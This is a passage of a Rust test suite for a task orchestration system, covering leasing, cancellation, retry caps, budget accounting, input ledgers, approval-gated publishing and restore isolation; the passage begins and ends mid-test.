    h.heartbeat("r1", &[], 1);

    h.apply_input(Input::SubmitTask {
        from: Harness::id("op"),
        command_id: "s-a".into(),
        spec: Box::new(standalone_spec("ta", "src/a.rs", 20, true)),
    });
    h.apply_input(Input::SubmitTask {
        from: Harness::id("op"),
        command_id: "s-b".into(),
        spec: Box::new(standalone_spec("tb", "src/b.rs", 20, false)),
    });
    let lref_a = h.start_active_attempt("ta");
    assert_eq!(h.state.tasks["tb"].state, TaskState::Queued);
    assert_eq!(h.state.tasks["tb"].reason, WaitReason::RunnerSlot.text());

    // Case 1: Task A enters CancelRequested -> disjoint-path Task B MUST NOT steal the slot!
    let rev_a = h.state.tasks["ta"].rev;
    h.cmd(
        "op",
        Kind::Cancel(v1::Cancel { task: "ta".into(), expected_rev: rev_a, submit_command: String::new() }),
    );
    assert_eq!(h.state.tasks["ta"].state, TaskState::CancelRequested);
    h.heartbeat("r1", &[], 1);
    assert_eq!(h.state.tasks["tb"].state, TaskState::Queued);
    assert!(h.state.tasks["tb"].active_attempt.is_none());

    // Stop proof for Task A frees the slot -> Task B immediately launches
    h.report_stopped(&lref_a);
    assert_eq!(h.state.tasks["ta"].state, TaskState::Cancelled);
    assert_eq!(h.state.tasks["tb"].state, TaskState::Leased);

    // Case 2: Task B completes WITHOUT explicit exit proof -> enters UnprovenStop!
    let lref_b = h.start_active_attempt("tb");
    h.apply_input(Input::SubmitTask {
        from: Harness::id("op"),
        command_id: "s-c".into(),
        spec: Box::new(standalone_spec("tc", "src/c.rs", 20, false)),
    });
    let d_comp = h.msg(
        "r1",
        Body::Complete(v1::Complete {
            r#ref: Some(lref_b.clone()),
            last_chunk: 0,
            manifest: "man-b".into(),
            cost_units: 5,
        }),
    );
    assert!(error_of(&d_comp).is_none());
    assert!(h.state.tasks["tb"].unproven.contains(&lref_b.attempt));
    // Disjoint-path Task C MUST STILL BE BLOCKED because lref_b is in UnprovenStop!
    h.heartbeat("r1", &[], 1);
    assert_eq!(h.state.tasks["tc"].state, TaskState::Queued);
    assert!(h.state.tasks["tc"].active_attempt.is_none());

    // Explicit exit proof for Task B finally frees the slot for Task C!
    h.report_stopped(&lref_b);
    assert!(h.state.tasks["tb"].unproven.is_empty());
    assert_eq!(h.state.tasks["tc"].state, TaskState::Leased);
}

#[test]
fn retry_safe_requires_empty_unproven_and_caps_at_one_auto_retry() {
    let mut h = Harness::new(vec![
        dev("op", &all_roles()),
        dev("r1", &[Role::Read, Role::Execute]),
        dev("r2", &[Role::Read, Role::Execute]),
    ]);
    h.configure_policy_and_repo(default_policy(&["r1", "r2"]), "r2");
    h.bind_host("r1", "h1", false, true);
    h.bind_host("r2", "h2", false, true);
    h.heartbeat("r1", &[], 2);
    h.heartbeat("r2", &[], 2);

    h.apply_input(Input::SubmitTask {
        from: Harness::id("op"),
        command_id: "s-retry".into(),
        spec: Box::new(standalone_spec("tr", "src/r.rs", 20, true)),
    });
    let a1 = h.start_active_attempt("tr");

    // Lease expires without exit proof -> Reconciling, NO auto-retry while unproven is non-empty!
    h.advance_ms(h.state.ws().limits.lease_ttl_ms + 1);
    h.apply_input(Input::Tick);
    h.heartbeat("r1", &[], 2);
    h.heartbeat("r2", &[], 2);
    assert_eq!(h.state.tasks["tr"].state, TaskState::Reconciling);
    assert!(!h.state.tasks["tr"].unproven.is_empty());
    assert_eq!(h.state.tasks["tr"].auto_retries, 0);

    // ResolveTask(Retry) MUST be rejected while unproven is non-empty!
    let rev = h.state.tasks["tr"].rev;
    let d_bad = h.cmd(
        "op",
        Kind::ResolveTask(v1::ResolveTask {
            task: "tr".into(),
            expected_rev: rev,
            resolution: v1::Resolution::Retry as i32,
        }),
    );
    assert_eq!(error_of(&d_bad), Some(ErrorCode::ResultUnknown));

    // Once cost is resolved and exit proof arrives, auto-retry #1 runs
    h.apply_input(Input::ResolveCost {
        from: Harness::id("op"),
        command_id: "rc-1".into(),
        attempt: a1.attempt.clone(),
        request_id: String::new(),
        units: 2,
    });
    h.report_stopped(&a1);
    assert_eq!(h.state.tasks["tr"].auto_retries, 1);
    assert_eq!(h.state.tasks["tr"].state, TaskState::Leased);

    // Second attempt expires + settles -> NO second auto-retry (hard cap = 1 auto-retry / 2 total)
    let a2 = h.start_active_attempt("tr");
    h.advance_ms(h.state.ws().limits.lease_ttl_ms + 1);
    h.apply_input(Input::Tick);
    h.apply_input(Input::ResolveCost {
        from: Harness::id("op"),
        command_id: "rc-2".into(),
        attempt: a2.attempt.clone(),
        request_id: String::new(),
        units: 2,
    });
    h.report_stopped(&a2);
    assert_eq!(h.state.tasks["tr"].state, TaskState::Reconciling);
    assert_eq!(h.state.tasks["tr"].auto_retries, 1);
}

#[test]
fn approval_before_exit_race_and_same_path_wait_without_deadlock() {
    let mut h = Harness::new(vec![
        dev("op", &all_roles()),
        dev("r1", &[Role::Read, Role::Execute]),
        dev("r2", &[Role::Read, Role::Execute]),
    ]);
    h.configure_policy_and_repo(default_policy(&["r1", "r2"]), "r2");
    h.bind_host("r1", "h1", false, true);
    h.bind_host("r2", "h2", false, true);
    h.heartbeat("r1", &[], 2);
    h.heartbeat("r2", &[], 2);

    // Submit two tasks on the SAME path src/shared.rs
    h.apply_input(Input::SubmitTask {
        from: Harness::id("op"),
        command_id: "sp-1".into(),
        spec: Box::new(standalone_spec("tp1", "src/shared.rs", 20, false)),
    });
    h.apply_input(Input::SubmitTask {
        from: Harness::id("op"),
        command_id: "sp-2".into(),
        spec: Box::new(standalone_spec("tp2", "src/shared.rs", 20, false)),
    });
    let a1 = h.start_active_attempt("tp1");
    assert_eq!(h.state.tasks["tp2"].state, TaskState::Queued);
    assert_eq!(h.state.tasks["tp2"].reason, WaitReason::PathLock.text());

    // tp1 requests typed canonical external effect -> suspended to WaitingApproval while a1 is still unproven
    let runner1 = h.state.attempts[&a1.attempt].runner.clone();
    let d_eff = h.apply_input(Input::RequestEffectV2 {
        from: Harness::id(&runner1),
        lease: a1.clone(),
        request: CanonicalEffectRequest {
            kind: EffectKind::ExternalRemote,
            target: "https://api.example.com/hook".into(),
            expected_old: String::new(),
            canonical_payload: br#"{"op":"notify"}"#.to_vec(),
            origin_call_id: "call-tp1".into(),
            durable_call_seq: 1,
        },
        checkpoint: "cp1".into(),
        last_chunk: 0,
        verification_trust: VerificationTrust::IndependentVerified,
    });
    assert!(d_eff.refused.is_none(), "{d_eff:?}");
    assert_eq!(h.state.tasks["tp1"].state, TaskState::WaitingApproval);
    assert!(!h.state.tasks["tp1"].unproven.is_empty());

    // Approval arrives BEFORE a1 exits!
    let ap = h.state.unified.approvals.values().next().unwrap().clone();
    let eff = h.state.unified.effects[&ap.action_id].clone();
    assert_eq!(eff.action_id, eff.intent_key);
    let d_dec = h.cmd(
        "op",
        Kind::DecideV2(v1::DecideV2 {
            approval: ap.id.clone(),
            action_id: eff.action_id.clone(),
            kind: EffectKindV2::ExternalRemote as i32,
            params_digest: eff.params_digest.to_vec(),
            policy_generation: ap.policy_generation,
            expires_at_ms: ap.expires_at_ms,
            verification_trust: eff.trust as i32,
            verdict: Verdict::Approve as i32,
        }),
    );
    assert!(error_of(&d_dec).is_none(), "{d_dec:?}");
    // Effect is Authorized (NOT Sending yet!), tp1 is Queued waiting for StopProof, and tp2 STILL waits on PathLock!
    assert_eq!(h.state.unified.effects[&eff.action_id].state, EffectState::Authorized);
    assert!(d_dec.unified_actions.is_empty());
    assert_eq!(h.state.tasks["tp1"].state, TaskState::Queued);
    assert_eq!(h.state.tasks["tp1"].reason, WaitReason::StopProof.text());
    assert_eq!(h.state.tasks["tp2"].state, TaskState::Queued);

    // Resolve a1's open cost & report Stopped -> tp1 excludes its OWN path lock and resumes!
    h.apply_input(Input::ResolveCost {
        from: Harness::id("op"),
        command_id: "rc-p1".into(),
        attempt: a1.attempt.clone(),
        request_id: String::new(),
        units: 1,
    });
    h.report_stopped(&a1);
    assert_eq!(h.state.tasks["tp1"].state, TaskState::Leased);
    assert_eq!(h.state.tasks["tp2"].state, TaskState::Queued);

    // Complete & verify tp1 -> tp2 finally acquires src/shared.rs with zero deadlock!
    let a2 = h.start_active_attempt("tp1");
    h.complete_and_stop(&a2, "man-p1", 4);
    let vj = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::NodeVerify && j.task.as_deref() == Some("tp1"))
        .unwrap()
        .assignment_id
        .clone();
    h.pass_job(&vj, None);
    let build_j = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::BuildCandidate && j.task.as_deref() == Some("tp1"))
        .unwrap()
        .assignment_id
        .clone();
    let cand = Candidate {
        integration_gen: 1,
        candidate_kind: "standalone_task".into(),
        candidate_sha: "sha-tp1".into(),
        bundle_sha256: sha256(b"b"),
        diff_object_sha256: sha256(b"d"),
        diff_complete: true,
        test_digest: sha256(b"t"),
        test_log_object_sha256: sha256(b"tl"),
        publish_ref: "refs/heads/wovra/tp1".into(),
    };
    h.pass_job(&build_j, Some(cand));
    assert_eq!(h.state.tasks["tp1"].state, TaskState::Succeeded);
    assert_eq!(h.state.tasks["tp2"].state, TaskState::Leased);
}

// ============================================================================
// 3. Unified Conservation Budget Ledger
// ============================================================================

#[test]
fn budget_conservation_request_vs_usage_seq_and_cost_unknown_lock() {
    let mut h = Harness::new(vec![dev("op", &all_roles()), dev("r1", &[Role::Read, Role::Execute])]);
    h.configure_policy_and_repo(default_policy(&["r1"]), "r1");
    h.bind_host("r1", "h1", false, true);
    h.heartbeat("r1", &[], 2);

    h.apply_input(Input::SubmitTask {
        from: Harness::id("op"),
        command_id: "b-1".into(),
        spec: Box::new(standalone_spec("tb1", "src/b.rs", 30, false)),
    });
    let a1 = h.start_active_attempt("tb1");

    // Hold 10 under req-1, settle 6 under usage_seq 1
    let d1 = h.apply_input(Input::Usage {
        attempt: a1.attempt.clone(),
        usage: Usage::Hold { request_id: "req-1".into(), units: 10 },
    });
    assert!(d1.refused.is_none());
    let d2 = h.apply_input(Input::Usage {
        attempt: a1.attempt.clone(),
        usage: Usage::Settle { request_id: "req-1".into(), usage_seq: 1, units: 6 },
    });
    assert!(d2.refused.is_none());

    // Idempotent duplicate usage_seq 1 succeeds; conflicting usage_seq 1 fails; reusing req-1 fails
    let d_dup = h.apply_input(Input::Usage {
        attempt: a1.attempt.clone(),
        usage: Usage::Settle { request_id: "req-1".into(), usage_seq: 1, units: 6 },
    });
    assert!(d_dup.refused.is_none());
    let d_bad_seq = h.apply_input(Input::Usage {
        attempt: a1.attempt.clone(),
        usage: Usage::Settle { request_id: "req-1".into(), usage_seq: 1, units: 7 },
    });
    assert_eq!(d_bad_seq.refused.as_ref().map(|r| r.code), Some(ErrorCode::IdReused));
    let d_rehold = h.apply_input(Input::Usage {
        attempt: a1.attempt.clone(),
        usage: Usage::Hold { request_id: "req-1".into(), units: 10 },
    });
    assert_eq!(d_rehold.refused.as_ref().map(|r| r.code), Some(ErrorCode::IdReused));

    // Hold req-2 (12 units) then mark CostUnknown -> further holds refused until resolved!
    h.apply_input(Input::Usage {
        attempt: a1.attempt.clone(),
        usage: Usage::Hold { request_id: "req-2".into(), units: 12 },
    });
    h.apply_input(Input::Usage { attempt: a1.attempt.clone(), usage: Usage::Unknown });
    assert!(h.state.unified.budget.cost_unknown("tb1"));
    let d_locked = h.apply_input(Input::Usage {
        attempt: a1.attempt.clone(),
        usage: Usage::Hold { request_id: "req-3".into(), units: 1 },
    });
    assert_eq!(d_locked.refused.as_ref().map(|r| r.code), Some(ErrorCode::ResultUnknown));

    // Resolve both req-2 (5 units) and remainder (0 units) -> allowance settles and frees unused units
    h.apply_input(Input::ResolveCost {
        from: Harness::id("op"),
        command_id: "rc-req2".into(),
        attempt: a1.attempt.clone(),
        request_id: "req-2".into(),
        units: 5,
    });
    h.apply_input(Input::ResolveCost {
        from: Harness::id("op"),
        command_id: "rc-rem".into(),
        attempt: a1.attempt.clone(),
        request_id: String::new(),
        units: 0,
    });
    assert!(!h.state.unified.budget.cost_unknown("tb1"));
    assert_eq!(h.state.unified.budget.committed_for("tb1"), 11);
}

// ============================================================================
// 4. Per-Input Ledger, Same-Tx Complete/FollowUp & Skip-1-Apply-2
// ============================================================================

#[test]
fn input_ledger_zero_inputs_and_complete_vs_followup_and_skip_1_apply_2() {
    let mut h = Harness::new(vec![
        dev("op", &all_roles()),
        dev("r1", &[Role::Read, Role::Execute]),
        dev("r2", &[Role::Read, Role::Execute]),
    ]);
    h.configure_policy_and_repo(default_policy(&["r1", "r2"]), "r2");
    h.bind_host("r1", "h1", false, true);
    h.bind_host("r2", "h2", false, true);
    h.heartbeat("r1", &[], 2);
    h.heartbeat("r2", &[], 2);

    // 1. Zero inputs -> watermark 0, Complete succeeds
    h.apply_input(Input::SubmitTask {
        from: Harness::id("op"),
        command_id: "in-0".into(),
        spec: Box::new(standalone_spec("ti0", "src/i0.rs", 20, false)),
    });
    let a0 = h.start_active_attempt("ti0");
    assert!(h.state.input_ledger("ti0").is_empty());
    assert_eq!(h.state.tasks["ti0"].inputs_read, 0);
    h.complete_and_stop(&a0, "man-0", 2);
    assert_eq!(h.state.tasks["ti0"].state, TaskState::Verifying);

    // 2. Delivered (unassigned) input racing with Complete -> carries over in SAME tx, never dropped!
    h.apply_input(Input::SubmitTask {
        from: Harness::id("op"),
        command_id: "in-1".into(),
        spec: Box::new(standalone_spec("ti1", "src/i1.rs", 20, false)),
    });
    let a1 = h.start_active_attempt("ti1");
    let rev1 = h.state.tasks["ti1"].rev;
    h.cmd(
        "op",
        Kind::FollowUp(v1::FollowUp {
            task: "ti1".into(),
            expected_rev: rev1,
            text: "first follow-up".into(),
        }),
    );
    assert_eq!(h.state.input_ledger("ti1")[0].state, InputDeliveryState::Delivered);
    let r_a1 = h.state.attempts[&a1.attempt].runner.clone();
    let d_race = h.msg(
        &r_a1,
        Body::Complete(v1::Complete {
            r#ref: Some(a1.clone()),
            last_chunk: 0,
            manifest: "premature".into(),
            cost_units: 2,
        }),
    );
    assert!(error_of(&d_race).is_none());
    // Must NOT enter Verifying — requeued with input 1 carried back to Pending!
    assert_eq!(h.state.tasks["ti1"].state, TaskState::Queued);
    assert_eq!(h.state.input_ledger("ti1")[0].state, InputDeliveryState::Pending);
    h.report_stopped(&a1);

    // 3. Assigned input + Complete -> REJECTED with ResultUnknown, enters Reconciling, input becomes Uncertain!
    let a2 = h.start_active_attempt("ti1");
    let e1 = h.state.input_ledger("ti1")[0].clone();
    assert_eq!(e1.state, InputDeliveryState::Delivered);
    let r_a2 = h.state.attempts[&a2.attempt].runner.clone();
    let iref1 = InputRef {
        lease: a2.clone(),
        turn_id: "turn-a".into(),
        steer_id: "st-1".into(),
        input_no: 1,
        logical_input_id: e1.logical_input_id.clone(),
        delivery_no: e1.delivery_no,
    };
    let d_asg = h.apply_input(Input::AssignInput { from: Harness::id(&r_a2), input: iref1.clone() });
    assert!(d_asg.refused.is_none(), "{d_asg:?}");
    assert_eq!(h.state.input_ledger("ti1")[0].state, InputDeliveryState::Assigned);

    let d_rej = h.msg(
        &r_a2,
        Body::Complete(v1::Complete {
            r#ref: Some(a2.clone()),
            last_chunk: 0,
            manifest: "ambiguous".into(),
            cost_units: 2,
        }),
    );
    assert_eq!(error_of(&d_rej), Some(ErrorCode::ResultUnknown));
    assert_eq!(h.state.tasks["ti1"].state, TaskState::Reconciling);
    assert_eq!(h.state.input_ledger("ti1")[0].state, InputDeliveryState::Uncertain);
    h.report_stopped(&a2);

    // 4. Skip-1-apply-2: ReplaceWithNewInput (or MarkUserSkipped + FollowUp) skips input 1 -> applies input 2
    let e1_unc = h.state.input_ledger("ti1")[0].clone();
    let d_res = h.apply_input(Input::ResolveUncertainInput {
        from: Harness::id("op"),
        command_id: "res-in-1".into(),
        resolution: ResolveUncertainInput {
            task: "ti1".into(),
            logical_input_id: e1_unc.logical_input_id.clone(),
            expected_delivery_no: e1_unc.delivery_no,
            choice: InputResolution::ReplaceWithNewInput("replacement input 2".into()),
        },
    });
    assert!(d_res.refused.is_none(), "{d_res:?}");
    let led = h.state.input_ledger("ti1");
    assert_eq!(led.len(), 2);
    assert_eq!(led[0].state, InputDeliveryState::UserSkipped);
    assert_eq!(led[1].state, InputDeliveryState::Pending);

    // Resolvetask Retry to launch attempt 3 -> ONLY input 2 is delivered (never input 1!)
    let rev_rec = h.state.tasks["ti1"].rev;
    h.cmd(
        "op",
        Kind::ResolveTask(v1::ResolveTask {
            task: "ti1".into(),
            expected_rev: rev_rec,
            resolution: v1::Resolution::Retry as i32,
        }),
    );
    let a3 = h.start_active_attempt("ti1");
    let led = h.state.input_ledger("ti1");
    assert_eq!(led[0].state, InputDeliveryState::UserSkipped);
    assert_eq!(led[1].state, InputDeliveryState::Delivered);

    let r_a3 = h.state.attempts[&a3.attempt].runner.clone();
    let iref2 = InputRef {
        lease: a3.clone(),
        turn_id: "turn-b".into(),
        steer_id: "st-2".into(),
        input_no: 2,
        logical_input_id: led[1].logical_input_id.clone(),
        delivery_no: led[1].delivery_no,
    };
    assert!(
        h.apply_input(Input::AssignInput { from: Harness::id(&r_a3), input: iref2.clone() })
            .refused
            .is_none()
    );
    let d_set = h.apply_input(Input::SettleInput {
        from: Harness::id(&r_a3),
        input: iref2,
        outcome: InputDeliveryState::Applied,
    });
    assert!(d_set.refused.is_none());
    // Neither input 1 nor input 2 is redelivered, even though contiguous Applied prefix inputs_read == 0!
    assert_eq!(h.state.tasks["ti1"].inputs_read, 0);
    assert!(!d_set.send.iter().any(|(_, b)| matches!(b, Body::InputDelivery(_))));

    // Complete now succeeds cleanly!
    h.complete_and_stop(&a3, "man-final", 2);
    assert_eq!(h.state.tasks["ti1"].state, TaskState::Verifying);
}

// ============================================================================
// 5. Two-Phase Effect/Approval V2, Publish Gate & 3-Phase Restore + Outbound Ban
// ============================================================================

#[test]
fn two_phase_effect_v2_forbids_reuse_and_separates_publish_gate() {
    let mut h = Harness::new(vec![
        dev("op", &all_roles()),
        dev("r1", &[Role::Read, Role::Execute]),
        dev("r2", &[Role::Read, Role::Execute]),
    ]);
    h.configure_policy_and_repo(default_policy(&["r1", "r2"]), "r2");
    h.bind_host("r1", "h1", false, true);
    h.bind_host("r2", "h2", false, true);
    h.heartbeat("r1", &[], 2);
    h.heartbeat("r2", &[], 2);

    // Running task CANNOT request EffectKindV2::GitPublish
    h.apply_input(Input::SubmitTask {
        from: Harness::id("op"),
        command_id: "t-pub".into(),
        spec: Box::new(standalone_spec("tpub", "src/p.rs", 20, false)),
    });
    let a1 = h.start_active_attempt("tpub");
    let r_a1 = h.state.attempts[&a1.attempt].runner.clone();
    let d_forbid = h.msg(
        &r_a1,
        Body::EffectRequestV2(v1::EffectRequestV2 {
            r#ref: Some(a1.clone()),
            action_id: "bad-pub".into(),
            kind: EffectKindV2::GitPublish as i32,
            target: "repo-1#main".into(),
            expected_old: "base-sha-0".into(),
            params_digest: sha256(b"x").to_vec(),
            checkpoint: "cp".into(),
            last_chunk: 0,
            verification_trust: VerificationTrust::IndependentVerified as i32,
            ..Default::default()
        }),
    );
    assert_eq!(error_of(&d_forbid), Some(ErrorCode::PermissionDenied));

    // Complete, independently verify, and build candidate for standalone task
    h.complete_and_stop(&a1, "man-pub", 3);
    let vj = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::NodeVerify && j.task.as_deref() == Some("tpub"))
        .unwrap()
        .assignment_id
        .clone();
    h.pass_job(&vj, None);
    let bj = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::BuildCandidate && j.task.as_deref() == Some("tpub"))
        .unwrap()
        .assignment_id
        .clone();
    let cand = Candidate {
        integration_gen: 1,
        candidate_kind: "standalone_task".into(),
        candidate_sha: "sha-cand-pub".into(),
        bundle_sha256: sha256(b"bundle"),
        diff_object_sha256: sha256(b"diff"),
        diff_complete: true,
        test_digest: sha256(b"test"),
        test_log_object_sha256: sha256(b"test-log"),
        publish_ref: "refs/heads/wovra/tpub".into(),
    };
    h.pass_job(&bj, Some(cand));

    // Phase 1: DecideV2(Approve) ONLY transitions to Authorized, emits NO Publish action!
    let eff = h.state.unified.effects.values().find(|e| e.kind == EffectKind::GitPublish).unwrap().clone();
    let ap = h.state.unified.approvals[eff.approval.as_ref().unwrap()].clone();
    let d1 = h.cmd(
        "op",
        Kind::DecideV2(v1::DecideV2 {
            approval: ap.id.clone(),
            action_id: eff.action_id.clone(),
            kind: EffectKindV2::GitPublish as i32,
            params_digest: eff.params_digest.to_vec(),
            policy_generation: ap.policy_generation,
            expires_at_ms: ap.expires_at_ms,
            verification_trust: eff.trust as i32,
            verdict: Verdict::Approve as i32,
        }),
    );
    assert!(error_of(&d1).is_none());
    assert_eq!(h.state.unified.effects[&eff.action_id].state, EffectState::Authorized);
    assert!(d1.unified_actions.is_empty());

    // Phase 2: ConsumeAuthorization transitions ONCE to Sending(send_gen = 1) and emits Publish!
    let d2 = h.apply_input(Input::ConsumeAuthorization { action_id: eff.action_id.clone() });
    assert!(d2.refused.is_none());
    let sent = &h.state.unified.effects[&eff.action_id];
    assert_eq!(sent.state, EffectState::Sending);
    assert_eq!(sent.send_gen, 1);
    assert_eq!(h.state.unified.approvals[&ap.id].state, ApprovalState::Consumed);
    assert!(matches!(
        &d2.unified_actions[..],
        [UnifiedAction::Publish { device, authorization }] if device == "r2" && authorization.send_gen == 1
    ));

    // Second ConsumeAuthorization MUST fail!
    let d_reuse = h.apply_input(Input::ConsumeAuthorization { action_id: eff.action_id.clone() });
    assert_eq!(d_reuse.refused.as_ref().map(|r| r.code), Some(ErrorCode::VersionConflict));

    // Generic RemoteV2 MUST be rejected for GitPublish (requires bound PublishReceipt)!
    let d_gen_rem = h.apply_input(Input::RemoteV2 {
        action_id: eff.action_id.clone(),
        send_gen: 1,
        outcome: RemoteOutcome::NoResponse,
    });
    assert_eq!(d_gen_rem.refused.as_ref().map(|r| r.code), Some(ErrorCode::PermissionDenied));

    // Bound PublishReceipt(NoResponse) -> Unknown -> PublishProbe(ProvenAbsent): consumed authorization CANNOT be reused!
    let digest1 = binding_digest(&h.state.unified.effects[&eff.action_id]);
    let d_nr = h.apply_input(Input::PublishReceipt {
        from: Harness::id("r2"),
        action_id: eff.action_id.clone(),
        send_gen: 1,
        binding_digest: digest1,
        outcome: RemoteOutcome::NoResponse,
    });
    assert!(d_nr.refused.is_none());
    assert_eq!(h.state.unified.effects[&eff.action_id].state, EffectState::Unknown);
    let d_probe = h.apply_input(Input::PublishProbe {
        from: Harness::id("r2"),
        action_id: eff.action_id.clone(),
        send_gen: 1,
        binding_digest: digest1,
        publish_ref: "refs/heads/wovra/tpub".into(),
        candidate_sha: "sha-cand-pub".into(),
        outcome: ProbeOutcome::ProvenAbsent,
    });
    assert!(d_probe.refused.is_none());
    // Re-proposed with a NEW Pending approval; ConsumeAuthorization without new DecideV2 fails!
    assert_eq!(h.state.unified.effects[&eff.action_id].state, EffectState::Proposed);
    let d_no_reuse = h.apply_input(Input::ConsumeAuthorization { action_id: eff.action_id.clone() });
    assert_eq!(d_no_reuse.refused.as_ref().map(|r| r.code), Some(ErrorCode::VersionConflict));

    // Approve the new approval, consume (send_gen = 2), and deliver PublishReceipt from frozen publisher r2!
    let ap2 =
        h.state.unified.approvals[h.state.unified.effects[&eff.action_id].approval.as_ref().unwrap()].clone();
    assert_ne!(ap2.id, ap.id);
    h.cmd(
        "op",
        Kind::DecideV2(v1::DecideV2 {
            approval: ap2.id.clone(),
            action_id: eff.action_id.clone(),
            kind: EffectKindV2::GitPublish as i32,
            params_digest: eff.params_digest.to_vec(),
            policy_generation: ap2.policy_generation,
            expires_at_ms: ap2.expires_at_ms,
            verification_trust: eff.trust as i32,
            verdict: Verdict::Approve as i32,
        }),
    );
    h.apply_input(Input::ConsumeAuthorization { action_id: eff.action_id.clone() });
    let digest = binding_digest(&h.state.unified.effects[&eff.action_id]);
    // Non-publisher r1 is rejected
    let bad_pub = h.apply_input(Input::PublishReceipt {
        from: Harness::id("r1"),
        action_id: eff.action_id.clone(),
        send_gen: 2,
        binding_digest: digest,
        outcome: RemoteOutcome::Done { receipt: "refs/heads/wovra/tpub".into() },
    });
    assert_eq!(bad_pub.refused.as_ref().map(|r| r.code), Some(ErrorCode::PermissionDenied));
    // Frozen publisher r2 succeeds
    let ok_pub = h.apply_input(Input::PublishReceipt {
        from: Harness::id("r2"),
        action_id: eff.action_id.clone(),
        send_gen: 2,
        binding_digest: digest,
        outcome: RemoteOutcome::Done { receipt: "refs/heads/wovra/tpub".into() },
    });
    assert!(ok_pub.refused.is_none());
    assert_eq!(h.state.unified.effects[&eff.action_id].state, EffectState::Done);
}

#[test]
fn graph_node_cannot_use_standalone_publish_entry() {
    let mut h = Harness::new(vec![
        dev("op", &all_roles()),
        dev("r1", &[Role::Read, Role::Execute]),
        dev("r2", &[Role::Read, Role::Execute]),
    ]);
    h.configure_policy_and_repo(default_policy(&["r1", "r2"]), "r2");
    h.bind_host("r1", "h1", false, true);
    h.bind_host("r2", "h2", false, true);
    h.heartbeat("r1", &[], 2);
    h.heartbeat("r2", &[], 2);

    let p = plan(vec![node_spec("a", &[], &["src/a.rs"], "cargo test", 10, &[])], 10, "cargo test");
    h.cmd(
        "op",
        Kind::CreateGraph(v1::CreateGraph {
            graph_id: "g-np".into(),
            session: SESSION.into(),
            plan: Some(p),
        }),
    );
    let tid = h.state.unified.nodes_of("g-np", 1)["a"].task.clone().unwrap();
    // Graph node has no publish_key and RequestPublish(EffectSubject::Task(tid)) is denied
    assert!(h.state.unified.tasks[&tid].publish_key.is_none());
    let d = h.apply_input(Input::RequestPublish {
        from: Harness::id("op"),
        command_id: "rp-1".into(),
        subject: EffectSubject::Task(tid),
    });
    assert_eq!(d.refused.as_ref().map(|r| r.code), Some(ErrorCode::PermissionDenied));
}

#[test]
fn three_phase_restore_blocks_on_open_sub_allowance_and_bans_all_outbound_actions() {
    let mut h = Harness::new(vec![
        dev("op", &all_roles()),
        dev("r1", &[Role::Read, Role::Execute]),
        dev("r2", &[Role::Read, Role::Execute]),
    ]);
    h.configure_policy_and_repo(default_policy(&["r1", "r2"]), "r2");
    h.bind_host("r1", "h1", false, true);
    h.bind_host("r2", "h2", false, true);
    h.heartbeat("r1", &[], 2);
    h.heartbeat("r2", &[], 2);

    // Start a task with an open sub-allowance (budget 50) + an in-flight v1 effect
    h.apply_input(Input::SubmitTask {
        from: Harness::id("op"),
        command_id: "res-t".into(),
        spec: Box::new(standalone_spec("tres", "src/res.rs", 50, false)),
    });
    let a1 = h.start_active_attempt("tres");
    h.apply_input(Input::Usage {
        attempt: a1.attempt.clone(),
        usage: Usage::Hold { request_id: "req-open".into(), units: 20 },
    });

    let old_home = h.state.ws().home_id.clone();
    let old_epoch = h.state.ws().epoch;

    // Phase 1: RestoredAs -> RestoredReadOnly; ZERO outbound actions (no ProbeRemote, no Lease, no Verify)!
    let d_rest = h.apply_input(Input::RestoredAs {
        home_id: "home-restored".into(),
        restore_instance_id: "ri-1".into(),
    });
    assert_eq!(h.state.ws().mode, HomeMode::RestoredReadOnly);
    assert!(d_rest.actions.iter().all(|a| matches!(a, Action::Disconnect { .. })));
    assert!(d_rest.unified_actions.is_empty());
    assert!(h.state.pending_actions().is_empty());
    assert!(h.state.pending_unified_actions().is_empty());

    // Cannot reconcile or activate before isolation proof
    let all_facts = RestoreFacts {
        revocations_complete: true,
        invites_cleared: true,
        deletions_checked: true,
        objects_verified: true,
    };
    let d_early_rec = h.apply_input(Input::ReconcileRestoredState {
        restore_instance_id: "ri-1".into(),
        revoked: vec![],
        facts: all_facts,
    });
    assert_eq!(d_early_rec.refused.as_ref().map(|r| r.code), Some(ErrorCode::VersionConflict));
    let d_early_act = h.apply_input(Input::ActivateRestoredHome { restore_instance_id: "ri-1".into() });
    assert_eq!(d_early_act.refused.as_ref().map(|r| r.code), Some(ErrorCode::VersionConflict));

    // Wrong old_home_id rejected
    let d_bad_proof = h.apply_input(Input::RecordIsolationProof(IsolationProof {
        restore_instance_id: "ri-1".into(),
        old_home_id: "wrong-home".into(),
        old_home_epoch: old_epoch,
        evidence: "signed-receipt".into(),
    }));
    assert_eq!(d_bad_proof.refused.as_ref().map(|r| r.code), Some(ErrorCode::PermissionDenied));

    // Phase 2: RecordIsolationProof -> RestorePhase::Isolated (wire mode STILL RestoredReadOnly, outbound STILL banned!)
    let d_proof = h.apply_input(Input::RecordIsolationProof(IsolationProof {
        restore_instance_id: "ri-1".into(),
        old_home_id: old_home,
        old_home_epoch: old_epoch,
        evidence: "signed-sealed-receipt".into(),
    }));
    assert!(d_proof.refused.is_none());
    assert_eq!(h.state.ws().limits.restore.as_deref().unwrap().phase, RestorePhase::Isolated);
    assert!(h.state.pending_actions().is_empty());
    assert!(h.state.pending_unified_actions().is_empty());

    // ReconcileRestoredState freezes the open sub-allowance (50 = 20 held req + 30 remainder) into blocking items!
    let d_rec = h.apply_input(Input::ReconcileRestoredState {
        restore_instance_id: "ri-1".into(),
        revoked: vec![],
        facts: all_facts,
    });
    assert!(d_rec.refused.is_none());
    let stage = h.state.ws().limits.restore.as_deref().unwrap().clone();
    assert!(stage.items_scanned);
    assert!(!stage.reconcile_stage_committed);
    assert!(h.state.unified.budget.cost_unknown("tres"));
    let billing_req = stage.items.iter().find(|i| i.kind == RestoreItemKind::Billing).unwrap().clone();
    let billing_rem =
        stage.items.iter().find(|i| i.kind == RestoreItemKind::BillingAllowance).unwrap().clone();
    assert_eq!(billing_req.max_units, 20);
    assert_eq!(billing_rem.max_units, 30);

    // Activation MUST fail while blocking items remain unresolved!
    let d_block = h.apply_input(Input::ActivateRestoredHome { restore_instance_id: "ri-1".into() });
    assert_eq!(d_block.refused.as_ref().map(|r| r.code), Some(ErrorCode::ResultUnknown));

